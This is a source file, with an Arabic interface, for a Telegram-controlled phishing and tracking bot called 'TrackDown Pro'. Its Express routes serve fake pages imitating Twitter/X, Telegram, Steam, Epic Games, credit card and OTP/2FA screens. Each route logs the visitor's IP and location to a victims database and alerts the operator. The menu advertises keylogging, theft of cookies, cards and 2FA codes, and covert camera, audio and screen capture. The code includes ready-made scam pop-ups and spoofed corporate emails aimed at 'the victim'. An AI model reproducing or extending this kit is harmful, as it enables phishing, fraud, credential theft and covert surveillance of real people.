// Twitter/X Template
app.get("/tw/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Twitter/X');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n𝕏 <b>Template:</b> X (Twitter)\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("twitter",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Telegram Template
app.get("/tg/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Telegram');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n✈️ <b>Template:</b> Telegram\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("telegram",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Steam Template
app.get("/st/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Steam');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🎮 <b>Template:</b> Steam\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("steam",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Epic Games Template
app.get("/ep/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Epic Games');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🎯 <b>Template:</b> Epic Games\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("epic",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Credit Card Template
app.get("/cc/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Credit Card');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n💳 <b>Template:</b> Credit Card\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("card",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// OTP/2FA Template
app.get("/otp/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'OTP/2FA');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🔑 <b>Template:</b> OTP/2FA\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("otp",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Fake Chat Support Template
app.get("/chat/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Fake Chat');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n💬 <b>Template:</b> Fake Chat\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("chat",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

// Spin Game Template
app.get("/game/:path/:uri", async (req,res)=>{
var ip; var d = new Date(); d=d.toJSON().slice(0,19).replace('T',':');
if (req.headers['x-forwarded-for']) {ip = req.headers['x-forwarded-for'].split(",")[0];} else if (req.connection && req.connection.remoteAddress) {ip = req.connection.remoteAddress;} else {ip = req.ip;}
if(req.params.path != null){
  const vpn = await saveVictim(req.params.path, ip, 'Spin Game');
  let vpnTag = vpn.isVPN ? '🔴 VPN' : '🟢 Real';
  bot.sendMessage(parseInt(req.params.path,36), `🔔 <b>Link Opened!</b>\n\n🎰 <b>Template:</b> Spin Game\n⚓ IP: <code>${ip}</code>\n🌍 ${vpn.city}, ${vpn.country}\n${vpnTag}`, {parse_mode: "HTML"});
  res.render("game",{ip:ip,time:d,url:atob(req.params.uri),uid:req.params.path,a:hostURL,t:use1pt});
} else { res.redirect("https://t.me/th30neand0nly0ne"); }
});

bot.on('message', async (msg) => {
const chatId = msg.chat.id;

if(msg?.reply_to_message?.text=="🌐 Enter Your URL"){
 createLink(chatId,msg.text); 
}

if(msg?.reply_to_message?.text?.includes("Enter Broadcast Message")){
    broadcast(chatId, msg.text);
}
  
if(msg.text=="/start"){
saveBotUser(chatId, msg.chat.username, msg.chat.first_name);
var m={
reply_markup:JSON.stringify({"inline_keyboard":[
  [{text:"🎯 إنشاء رابط تتبع",callback_data:"crenew"}],
  [{text:"━━━━ 📊 لوحة التحكم ━━━━",callback_data:"none"}],
  [{text:"📈 إحصائياتي",callback_data:"mystats"},{text:"👥 سجل الضحايا",callback_data:"myvictims"}],
  [{text:"📊 إحصائيات متقدمة",callback_data:"advanced_stats"},{text:"📋 تقارير يومية",callback_data:"daily_report"}],
  [{text:"📤 تصدير CSV",callback_data:"export_csv"},{text:"🚫 حظر IP",callback_data:"block_ip"}],
  [{text:"━━━━ 📞 التواصل ━━━━",callback_data:"none"}],
  [{text:"📱 مكالمات Twilio",callback_data:"spamcalls"},{text:"💬 SMS جماعي",callback_data:"sms_bulk"}],
  [{text:"━━━━ ⚙️ الإعدادات ━━━━",callback_data:"none"}],
  [{text:"🔔 ربط Discord",callback_data:"set_discord"},{text:"🌟 دول VIP",callback_data:"set_vip"}],
  [{text:"💬 رسائل وهمية",callback_data:"fake_msg"},{text:"📧 بريد وهمي",callback_data:"fake_email"}],
  [{text:"📱 QR Code",callback_data:"qr_code"},{text:"🛡️ إعدادات VPN",callback_data:"vpn_settings"}],
  [{text:"📍 تتبع GPS مستمر",callback_data:"live_gps"},{text:"📹 تسجيل شاشة",callback_data:"screen_record"}],
  [{text:"📢 بث جماعي",callback_data:"broadcast"}],
  [{text:"❓ المساعدة",callback_data:"help"}]
]})
};

const welcomeMsg = `
╔═══════════════════════════════╗
      🔥 <b>TrackDown Pro v5.1</b> 🔥
╚═══════════════════════════════╝

✨ <b>مرحباً ${msg.chat.first_name}!</b>

أقوى أداة تتبع متكاملة مع <b>26 قالباً</b> احترافياً
+ <b>50+ ميزة تتبع متقدمة!</b>

┌─────────────────────────────┐
│  <b>📌 المميزات الجبارة:</b>
├─────────────────────────────┤
│ 📍 GPS + تتبع مستمر كل 60ث
│ 📸 سيلفي + كاميرا خلفية
│ 🎥 تسجيل فيديو 5 ثواني
│ 🔊 تسجيل صوت محيطي 10ث
│ 🖥️ تسجيل الشاشة
│ 📱 جهات الاتصال كاملة
│ ⌨️ Keylogger متقدم
│ 🌐 WebRTC IP Leak
│ 🍪 Session/Cookies
│ 🔍 بصمة المتصفح/GPU
│ 🕵️ كشف VPN/Incognito
│ 💳 سرقة البطاقات
│ 🔑 OTP/2FA Grabber
│ 📧 Email Harvester
│ 🖱️ تتبع النقرات
│ 📋 نسخ/لصق Spy
│ 🤖 Anti-Bot Protection
│ 📞 مكالمات + SMS Twilio
└─────────────────────────────┘

┌─────────────────────────────┐
│  <b>📂 القوالب (26 قالب):</b>
├─────────────────────────────┤
│ 🛡️ Cloudflare │ 🔐 Login
│ 🎁 Prize      │ 📸 Instagram
│ 👻 Snapchat   │ 💬 WhatsApp
│ 🏦 Bank       │ 🎬 Netflix
│ 💳 PayPal     │ 🔍 Google
│ 📘 Facebook   │ 🎵 TikTok
│ 🛒 Amazon     │ 🍎 Apple
│ 🪟 Microsoft  │ 💼 LinkedIn
│ 𝕏 Twitter    │ ✈️ Telegram
│ 🎮 Steam      │ 🎯 Epic
│ 💳 Card       │ 🔑 OTP
│ 💬 Chat       │ 🎰 Game
│ ⚙️ Custom     │ 🖼️ WebView
└─────────────────────────────┘

╔═══════════════════════════════╗
      💫 <b>تابعني للمزيد!</b> 💫
╚═══════════════════════════════╝

🎵 <b>TikTok:</b> <a href="https://www.tiktok.com/@4o0_v">@4o0_v</a>
📸 <b>Instagram:</b> <a href="https://www.instagram.com/4o0_v">@4o0_v</a>

💎 <b>تريد نسخة خاصة من البوت؟</b>
تواصل معي عبر انستقرام أو تيك توك!

👇 <b>اختر من القائمة للبدء:</b>
`;

bot.sendMessage(chatId, welcomeMsg, {parse_mode: "HTML", ...m});
}
else if(msg.text=="/create"){
createNew(chatId);
}
else if(msg.text=="/help"){
sendHelp(chatId);
}
else if(msg.text=="/stats"){
    sendStats(chatId);
}
});

bot.on('callback_query',async function onCallbackQuery(callbackQuery) {
bot.answerCallbackQuery(callbackQuery.id);
const chatId = callbackQuery.message.chat.id;

if(callbackQuery.data=="crenew"){
createNew(chatId);
} else if(callbackQuery.data=="help"){
  sendHelp(chatId);
} else if(callbackQuery.data=="stats"){
    sendStats(chatId);
} else if(callbackQuery.data=="broadcast"){
    bot.sendMessage(chatId, "📢 Enter Broadcast Message", {reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="fake_msg"){
    const fakeTypes = {
        inline_keyboard: [
            [{text: "━━━ 🔒 الأمان ━━━", callback_data: "none"}],
            [{text: "⚠️ تحذير أمني عاجل", callback_data: "fake_security"}, {text: "🛡️ تم اختراق حسابك", callback_data: "fake_hacked"}],
            [{text: "🔐 تحقق من هويتك", callback_data: "fake_verify"}, {text: "⏰ جلستك انتهت", callback_data: "fake_session"}],
            [{text: "🚨 محاولة دخول مشبوهة", callback_data: "fake_login_alert"}],
            [{text: "━━━ 🎁 العروض ━━━", callback_data: "none"}],
            [{text: "🎉 ربحت جائزة!", callback_data: "fake_prize"}, {text: "💰 ربحت مبلغ مالي", callback_data: "fake_money"}],
            [{text: "🎁 هدية مجانية", callback_data: "fake_gift"}, {text: "🏆 أنت الفائز!", callback_data: "fake_winner"}],
            [{text: "━━━ 📱 النظام ━━━", callback_data: "none"}],
            [{text: "🔄 تحديث مطلوب", callback_data: "fake_update"}, {text: "📲 تحديث التطبيق", callback_data: "fake_app_update"}],
            [{text: "⚡ خطأ في النظام", callback_data: "fake_error"}, {text: "🔋 البطارية منخفضة", callback_data: "fake_battery"}],
            [{text: "━━━ 💬 الرسائل ━━━", callback_data: "none"}],
            [{text: "💌 رسالة جديدة", callback_data: "fake_message"}, {text: "📧 بريد مهم", callback_data: "fake_email_msg"}],
            [{text: "📞 مكالمة فائتة", callback_data: "fake_missed_call"}, {text: "💬 رسالة واتساب", callback_data: "fake_whatsapp"}],
            [{text: "━━━ 🏦 المالية ━━━", callback_data: "none"}],
            [{text: "🏦 تنبيه من البنك", callback_data: "fake_bank_alert"}, {text: "💳 بطاقتك معلقة", callback_data: "fake_card"}],
            [{text: "💸 تحويل مالي جديد", callback_data: "fake_transfer"}],
            [{text: "━━━ ⚙️ أخرى ━━━", callback_data: "none"}],
            [{text: "✏️ رسالة مخصصة", callback_data: "fake_custom"}, {text: "❌ إلغاء الرسالة", callback_data: "fake_clear"}],
            [{text: "🔙 رجوع", callback_data: "back_main"}]
        ]
    };
    bot.sendMessage(chatId, `💬 <b>الرسائل الوهمية المتقدمة</b>\n\n🎯 اختر نوع الرسالة التي تريد إظهارها للضحية:\n\n<i>✨ الرسالة ستظهر كنافذة منبثقة احترافية مع تصميم جذاب</i>`, {parse_mode: "HTML", reply_markup: JSON.stringify(fakeTypes)});
} else if(callbackQuery.data=="fake_security"){
    userFakeMsg.set(chatId, {type: "security", title: "⚠️ تنبيه أمني عاجل!", msg: "تم رصد نشاط غير معتاد على حسابك من جهاز غير معروف. يرجى التحقق من هويتك فوراً لحماية بياناتك.", icon: "🔒", color: "#dc3545"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>التحذير الأمني العاجل</b>\n\n📌 ستظهر للضحية كتنبيه أمني مقنع.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_hacked"){
    userFakeMsg.set(chatId, {type: "hacked", title: "🚨 تم اختراق حسابك!", msg: "تم الكشف عن محاولة اختراق لحسابك! تم تسجيل الدخول من موقع جغرافي مختلف. اضغط موافق لتأمين حسابك الآن.", icon: "🛡️", color: "#ff0000"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>تم اختراق حسابك</b>\n\n📌 رسالة مخيفة تدفع الضحية للتفاعل.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_login_alert"){
    userFakeMsg.set(chatId, {type: "login_alert", title: "🔔 محاولة دخول مشبوهة", msg: "تم محاولة تسجيل الدخول إلى حسابك من:\n📍 الموقع: غير معروف\n📱 الجهاز: جهاز جديد\n\nإذا لم تكن أنت، اضغط موافق لتأمين حسابك.", icon: "⚠️", color: "#ff6600"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>محاولة دخول مشبوهة</b>\n\n📌 تتضمن تفاصيل مقنعة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_prize"){
    userFakeMsg.set(chatId, {type: "prize", title: "🎉 تهانينا! لقد ربحت!", msg: "مبروك! لقد تم اختيارك عشوائياً للفوز بجائزة قيمة!\n\n🎁 الجائزة: iPhone 15 Pro Max\n\nاضغط موافق للمطالبة بجائزتك الآن!", icon: "🏆", color: "#28a745"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>الجائزة</b>\n\n📌 رسالة جذابة بجائزة مغرية.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_money"){
    userFakeMsg.set(chatId, {type: "money", title: "💰 لقد ربحت مبلغاً مالياً!", msg: "تهانينا! لقد ربحت $10,000 في السحب العشوائي!\n\n💵 المبلغ: $10,000\n📅 الصلاحية: 24 ساعة\n\nاضغط موافق لاستلام أموالك!", icon: "💵", color: "#ffc107"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>ربحت مبلغ مالي</b>\n\n📌 رسالة مغرية بمبلغ كبير.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_gift"){
    userFakeMsg.set(chatId, {type: "gift", title: "🎁 لديك هدية مجانية!", msg: "تم إرسال هدية مجانية إليك من صديق!\n\n🎀 نوع الهدية: بطاقة هدايا\n💰 القيمة: $500\n\nاضغط موافق لفتح هديتك!", icon: "🎀", color: "#e91e63"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>هدية مجانية</b>\n\n📌 رسالة جذابة بهدية.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_winner"){
    userFakeMsg.set(chatId, {type: "winner", title: "🏆 أنت الفائز الوحيد!", msg: "مبروك! تم اختيارك كالفائز الوحيد من بين 1,000,000 مشترك!\n\n🥇 المركز: الأول\n🎁 الجائزة: سيارة فاخرة\n\nاضغط موافق لتأكيد فوزك!", icon: "👑", color: "#9c27b0"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>أنت الفائز</b>\n\n📌 رسالة مثيرة بجائزة كبيرة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_update"){
    userFakeMsg.set(chatId, {type: "update", title: "🔄 تحديث أمني مطلوب", msg: "يجب تثبيت التحديث الأمني الجديد للمتابعة.\n\n📦 الإصدار: 2024.1.5\n🔒 نوع: تحديث أمني حرج\n\nاضغط موافق لتثبيت التحديث.", icon: "⬇️", color: "#17a2b8"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>التحديث المطلوب</b>\n\n📌 رسالة تقنية مقنعة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_app_update"){
    userFakeMsg.set(chatId, {type: "app_update", title: "📲 تحديث التطبيق متاح", msg: "يتوفر تحديث جديد للتطبيق يتضمن:\n\n✨ ميزات جديدة\n🐛 إصلاح الأخطاء\n🔒 تحسينات أمنية\n\nاضغط موافق للتحديث الآن.", icon: "📱", color: "#007bff"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>تحديث التطبيق</b>\n\n📌 رسالة تشبه إشعارات التحديث.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_error"){
    userFakeMsg.set(chatId, {type: "error", title: "⚡ خطأ في النظام", msg: "حدث خطأ غير متوقع في النظام!\n\n❌ رمز الخطأ: 0x80070005\n📋 الحل: إعادة التحقق\n\nاضغط موافق لإصلاح المشكلة.", icon: "⚠️", color: "#dc3545"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>خطأ في النظام</b>\n\n📌 رسالة تقنية تبدو حقيقية.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_battery"){
    userFakeMsg.set(chatId, {type: "battery", title: "🔋 تحذير البطارية", msg: "البطارية منخفضة جداً (5%)!\n\n⚡ وضع توفير الطاقة مطلوب\n🔌 يرجى شحن الجهاز\n\nاضغط موافق لتفعيل وضع الطوارئ.", icon: "🪫", color: "#ff5722"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>البطارية منخفضة</b>\n\n📌 رسالة تشبه تنبيهات النظام.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_message"){
    userFakeMsg.set(chatId, {type: "message", title: "💌 لديك رسالة جديدة!", msg: "تلقيت رسالة جديدة من شخص يعرفك!\n\n👤 المرسل: صديق قديم\n📝 الموضوع: أخبار مهمة\n\nاضغط موافق لقراءة الرسالة.", icon: "✉️", color: "#6c757d"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>الرسالة الجديدة</b>\n\n📌 رسالة تثير الفضول.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_email_msg"){
    userFakeMsg.set(chatId, {type: "email", title: "📧 بريد إلكتروني مهم", msg: "لديك بريد إلكتروني عاجل يتطلب انتباهك!\n\n📬 من: support@security.com\n📋 الموضوع: إجراء مطلوب\n\nاضغط موافق للاطلاع على التفاصيل.", icon: "📨", color: "#795548"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>بريد مهم</b>\n\n📌 رسالة رسمية.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_missed_call"){
    userFakeMsg.set(chatId, {type: "missed_call", title: "📞 مكالمة فائتة", msg: "لديك مكالمة فائتة من رقم مهم!\n\n📱 الرقم: +1 XXX-XXX-XXXX\n⏰ الوقت: منذ 5 دقائق\n🔄 المحاولات: 3\n\nاضغط موافق لمعاودة الاتصال.", icon: "📲", color: "#4caf50"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>مكالمة فائتة</b>\n\n📌 رسالة تشبه إشعارات المكالمات.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_whatsapp"){
    userFakeMsg.set(chatId, {type: "whatsapp", title: "💬 رسالة واتساب جديدة", msg: "لديك رسالة واتساب لم تُقرأ!\n\n👤 من: جهة اتصال مهمة\n📝 المعاينة: \"مرحباً، أحتاج مساعدتك في...\"\n\nاضغط موافق لفتح المحادثة.", icon: "💬", color: "#25D366"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>رسالة واتساب</b>\n\n📌 رسالة تشبه إشعارات واتساب.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_bank_alert"){
    userFakeMsg.set(chatId, {type: "bank_alert", title: "🏦 تنبيه من البنك", msg: "تم رصد معاملة مشبوهة على حسابك!\n\n💳 المبلغ: $2,500\n📍 الموقع: دولة أجنبية\n⏰ الوقت: الآن\n\nإذا لم تكن أنت، اضغط موافق لإيقاف المعاملة.", icon: "🏛️", color: "#1a237e"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>تنبيه البنك</b>\n\n📌 رسالة بنكية مخيفة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_card"){
    userFakeMsg.set(chatId, {type: "card", title: "💳 بطاقتك معلقة!", msg: "تم تعليق بطاقتك المصرفية مؤقتاً!\n\n❌ السبب: نشاط غير معتاد\n🔒 الحالة: معلقة\n\nاضغط موافق للتحقق من هويتك وإعادة تفعيل البطاقة.", icon: "💳", color: "#c62828"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>بطاقتك معلقة</b>\n\n📌 رسالة مالية عاجلة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_transfer"){
    userFakeMsg.set(chatId, {type: "transfer", title: "💸 تحويل مالي جديد", msg: "تم استلام تحويل مالي جديد!\n\n💰 المبلغ: $5,000\n👤 المرسل: غير معروف\n📋 الحالة: في انتظار القبول\n\nاضغط موافق لقبول التحويل.", icon: "💵", color: "#2e7d32"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>تحويل مالي</b>\n\n📌 رسالة مغرية بتحويل.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_verify"){
    userFakeMsg.set(chatId, {type: "verify", title: "🔐 مطلوب التحقق من الهوية", msg: "يرجى التحقق من هويتك لحماية حسابك.\n\n🛡️ السبب: نشاط غير معتاد\n⏰ المهلة: 24 ساعة\n\nاضغط موافق لبدء عملية التحقق.", icon: "✅", color: "#0288d1"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>التحقق من الهوية</b>\n\n📌 رسالة رسمية للتحقق.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_session"){
    userFakeMsg.set(chatId, {type: "session", title: "⏰ انتهت صلاحية الجلسة", msg: "انتهت جلستك لأسباب أمنية!\n\n🔒 السبب: انتهاء المهلة\n📱 الجهاز: هذا الجهاز\n\nيرجى تسجيل الدخول مرة أخرى للمتابعة.", icon: "🔄", color: "#546e7a"});
    bot.sendMessage(chatId, "✅ تم تفعيل رسالة <b>انتهاء الجلسة</b>\n\n📌 رسالة تقنية للجلسة.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_clear"){
    userFakeMsg.delete(chatId);
    bot.sendMessage(chatId, "❌ تم إلغاء الرسالة الوهمية.\n\nلن تظهر أي رسالة للضحية عند فتح الرابط التالي.", {parse_mode: "HTML"});
} else if(callbackQuery.data=="fake_custom"){
    waitingFakeCustom.add(chatId);
    bot.sendMessage(chatId, "✏️ <b>رسالة مخصصة</b>\n\nأرسل الرسالة التي تريد إظهارها للضحية بالشكل التالي:\n\n<code>العنوان | نص الرسالة</code>\n\n<i>مثال:</i>\n<code>تنبيه هام! | تم حظر حسابك مؤقتاً. اضغط موافق للاستئناف.</code>", {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
} else if(callbackQuery.data=="fake_email"){
    const emailButtons = {
        inline_keyboard: [
            [{text: "🔍 Google", callback_data: "email_google"}, {text: "📘 Facebook", callback_data: "email_facebook"}],
            [{text: "📷 Instagram", callback_data: "email_instagram"}, {text: "💬 WhatsApp", callback_data: "email_whatsapp"}],
            [{text: "🍎 Apple", callback_data: "email_apple"}, {text: "🪟 Microsoft", callback_data: "email_microsoft"}],
            [{text: "📦 Amazon", callback_data: "email_amazon"}, {text: "💰 PayPal", callback_data: "email_paypal"}],
            [{text: "🎬 Netflix", callback_data: "email_netflix"}, {text: "🏦 البنك", callback_data: "email_bank"}],
            [{text: "🚗 Uber", callback_data: "email_uber"}, {text: "🎵 Spotify", callback_data: "email_spotify"}],
            [{text: "💬 Discord", callback_data: "email_discord"}, {text: "💰 Binance", callback_data: "email_binance"}],
            [{text: "✈️ Telegram", callback_data: "email_telegram_app"}],
            [{text: "✏️ مخصص", callback_data: "email_custom"}],
            [{text: "📧 بريد جماعي", callback_data: "bulk_email"}],
            [{text: "⏰ جدولة بريد", callback_data: "schedule_email"}],
            [{text: "🔙 رجوع", callback_data: "back_main"}]
        ]
    };
    bot.sendMessage(chatId, `📧 <b>إرسال بريد وهمي</b>\n\n🏢 <b>15 شركة متاحة:</b>\nGoogle, Facebook, Instagram, WhatsApp, Apple, Microsoft, Amazon, PayPal, Netflix, البنك, Uber, Spotify, Discord, Binance, Telegram\n\n⚠️ <i>يتطلب إعداد SMTP أولاً</i>`, {parse_mode: "HTML", reply_markup: JSON.stringify(emailButtons)});
} else if(callbackQuery.data.startsWith("email_")){
    const template = callbackQuery.data.replace("email_", "");
    if(template === "custom") {
        emailState.set(chatId, {step: "custom_name"});
        bot.sendMessage(chatId, "✏️ أرسل اسم الشركة المستعارة:", {reply_markup: JSON.stringify({"force_reply": true})});
    } else if(emailTemplates[template]) {
        emailState.set(chatId, {step: "target_email", template: template});
        bot.sendMessage(chatId, `📧 تم اختيار: <b>${emailTemplates[template].name}</b>\n\nأرسل الآن البريد الإلكتروني للضحية:`, {parse_mode: "HTML", reply_markup: JSON.stringify({"force_reply": true})});
    }
} else if(callbackQuery.data=="mystats"){
    // Advanced statistics from database
    try {
        const victimsRes = await pool.query(`SELECT COUNT(*) as total, COUNT(CASE WHEN is_vpn THEN 1 END) as vpn_count FROM victims WHERE user_id = $1`, [chatId.toString(36)]);
        const credsRes = await pool.query(`SELECT COUNT(*) as total FROM credentials WHERE user_id = $1`, [chatId.toString(36)]);
        const countriesRes = await pool.query(`SELECT country, COUNT(*) as cnt FROM victims WHERE user_id = $1 GROUP BY country ORDER BY cnt DESC LIMIT 5`, [chatId.toString(36)]);
        
        let statsMsg = `📊 <b>إحصائياتك المتقدمة:</b>\n\n`;
        statsMsg += `👥 <b>إجمالي الضحايا:</b> ${victimsRes.rows[0]?.total || 0}\n`;
        statsMsg += `🔐 <b>بيانات الدخول:</b> ${credsRes.rows[0]?.total || 0}\n`;
        statsMsg += `🔴 <b>يستخدمون VPN:</b> ${victimsRes.rows[0]?.vpn_count || 0}\n\n`;
        
        if(countriesRes.rows.length > 0) {
            statsMsg += `🌍 <b>أكثر الدول:</b>\n`;
            countriesRes.rows.forEach((r, i) => {
                statsMsg += `${i+1}. ${r.country}: ${r.cnt}\n`;
            });
        }
        
        bot.sendMessage(chatId, statsMsg, {parse_mode: "HTML"});
    } catch(e) {
        bot.sendMessage(chatId, "📊 لا توجد بيانات بعد. ابدأ بإنشاء روابط!", {parse_mode: "HTML"});
    }
} else if(callbackQuery.data=="myvictims"){
    try {
        const res = await pool.query(`SELECT ip, country, city, template, is_vpn, created_at FROM victims WHERE user_id = $1 ORDER BY created_at DESC LIMIT 10`, [chatId.toString(36)]);
        
        if(res.rows.length === 0) {
            bot.sendMessage(chatId, "🗄️ لا يوجد ضحايا بعد!", {parse_mode: "HTML"});
            return;
        }
        
        let msg = `🗄️ <b>آخر 10 ضحايا:</b>\n\n`;
        res.rows.forEach((v, i) => {
            const vpnTag = v.is_vpn ? '🔴' : '🟢';
            msg += `${i+1}. ${vpnTag} <code>${v.ip}</code>\n   📍 ${v.city}, ${v.country}\n   📂 ${v.template}\n\n`;
        });
        
        bot.sendMessage(chatId, msg, {parse_mode: "HTML"});
    } catch(e) {
        bot.sendMessage(chatId, "خطأ في جلب البيانات", {parse_mode: "HTML"});
    }
} else if(callbackQuery.data=="sms_bulk"){
    if(!twilioClient) {
